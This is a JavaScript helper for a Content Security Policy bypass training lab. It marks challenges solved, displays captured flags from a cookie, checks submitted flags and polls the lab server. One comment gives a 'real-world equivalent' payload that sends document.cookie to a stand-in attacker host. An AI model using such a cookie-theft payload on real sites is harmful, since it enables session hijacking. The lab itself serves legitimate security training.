/* CSP Lab helper. Loaded by every challenge page (from 'self', /trusted/ or with a nonce). */
(function () {
  'use strict';

  var me = document.currentScript;
  var cid = null;
  try {
    cid = new URL(me ? me.src : '', location.href).searchParams.get('c');
  } catch (e) {}

  function readCookie(name) {
    var parts = document.cookie ? document.cookie.split(';') : [];
    for (var i = 0; i < parts.length; i++) {
      var part = parts[i].replace(/^\s+/, '');
      var eq = part.indexOf('=');
      if (eq === -1) continue;
      if (part.slice(0, eq) === name) {
        var value = part.slice(eq + 1);
        try { return decodeURIComponent(value); } catch (e) { return value; }
      }
    }
    return '';
  }

  function markWin() {
    if (!cid) return;
    try {
      (new Image()).src = location.origin + '/api/win?c=' + encodeURIComponent(cid) + '&t=' + Date.now();
    } catch (e) {}
  }

  /*
   * Lab helper used inside exploit payloads.
   * Beacons the lab server (so the challenge flips to SOLVED), then shows an alert.
   * Real-world equivalent: alert(document.domain) / fetch('//attacker/?'+document.cookie)
   */
  window.win = function (msg) {
    markWin();
    var hasMsg = (typeof msg === 'string' && msg);
    var text = hasMsg ? msg : 'CSP BYPASSED ✅ — your script executed!';
    if (!hasMsg) {
      var flag = readCookie('flag');
      if (flag) text += ' Flag captured: ' + flag;
    }
    setTimeout(function () {
      try { alert(text); } catch (e) {}
    }, 30);
  };

  function paintChallenge(solved) {
    var pill = document.getElementById('solved-pill');
    if (pill) {
      if (solved) {
        pill.textContent = 'SOLVED ✅';
        pill.classList.add('solved');
      }
    }
    var banner = document.getElementById('solved-banner');
    if (banner) banner.hidden = !solved;
  }

  function initFlagForm() {
    var form = document.getElementById('flag-form');
    if (!form) return;
    var input = document.getElementById('flag-input');
    var result = document.getElementById('flag-result');
    var button = form.querySelector('button[type="submit"]');

    function setResult(text, state) {
      if (!result) return;
      result.textContent = text;
      result.className = 'flag-result' + (state ? ' ' + state : '');
    }

    form.addEventListener('submit', function (ev) {
      ev.preventDefault();
      var value = input ? input.value.trim() : '';
      if (!value) {
        setResult('Type the flag from document.cookie first.', 'err');
        if (input) input.focus();
        return;
      }
      var checkCid = form.getAttribute('data-cid') || cid || '';
      setResult('Checking…', '');
      if (button) button.disabled = true;
      fetch(location.origin + '/api/check?c=' + encodeURIComponent(checkCid) +
            '&flag=' + encodeURIComponent(value), { cache: 'no-store' })
        .then(function (r) { return r.json(); })
        .then(function (data) {
          if (data && data.correct) {
            setResult('✅ Correct flag — verified and marked solved!', 'ok');
            paintChallenge(true);
          } else {
            setResult('❌ Wrong flag. Check document.cookie on this page and mind the leetspeak.', 'err');
          }
        })
        .catch(function () {
          setResult('⚠️ Could not reach the flag checker. Is the lab server still running?', 'err');
        })
        .then(function () {
          if (button) button.disabled = false;
        });
    });
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', initFlagForm);
  } else {
    initFlagForm();
  }

  if (cid) {
    function poll() {
      fetch(location.origin + '/api/status', { cache: 'no-store' })
        .then(function (r) { return r.json(); })
        .then(function (s) { paintChallenge(!!(s && s.solved && s.solved[cid])); })
        .catch(function () {});
    }
    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', poll);
    } else {
      poll();
    }
    setInterval(poll, 1200);
  } else {
    function dash() {
      fetch(location.origin + '/api/status', { cache: 'no-store' })
        .then(function (r) { return r.json(); })
        .then(function (s) {
          var solved = (s && s.solved) || {};
          document.querySelectorAll('[data-badge]').forEach(function (el) {
            var id = el.getAttribute('data-badge');
            if (solved[id]) {
              el.textContent = 'SOLVED ✅';
              el.classList.add('solved');
            } else {
              el.textContent = 'Open →';
              el.classList.remove('solved');
            }
          });
        })
        .catch(function () {});
    }
    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', dash);
    } else {
      dash();
    }
    setInterval(dash, 2000);
  }
})();
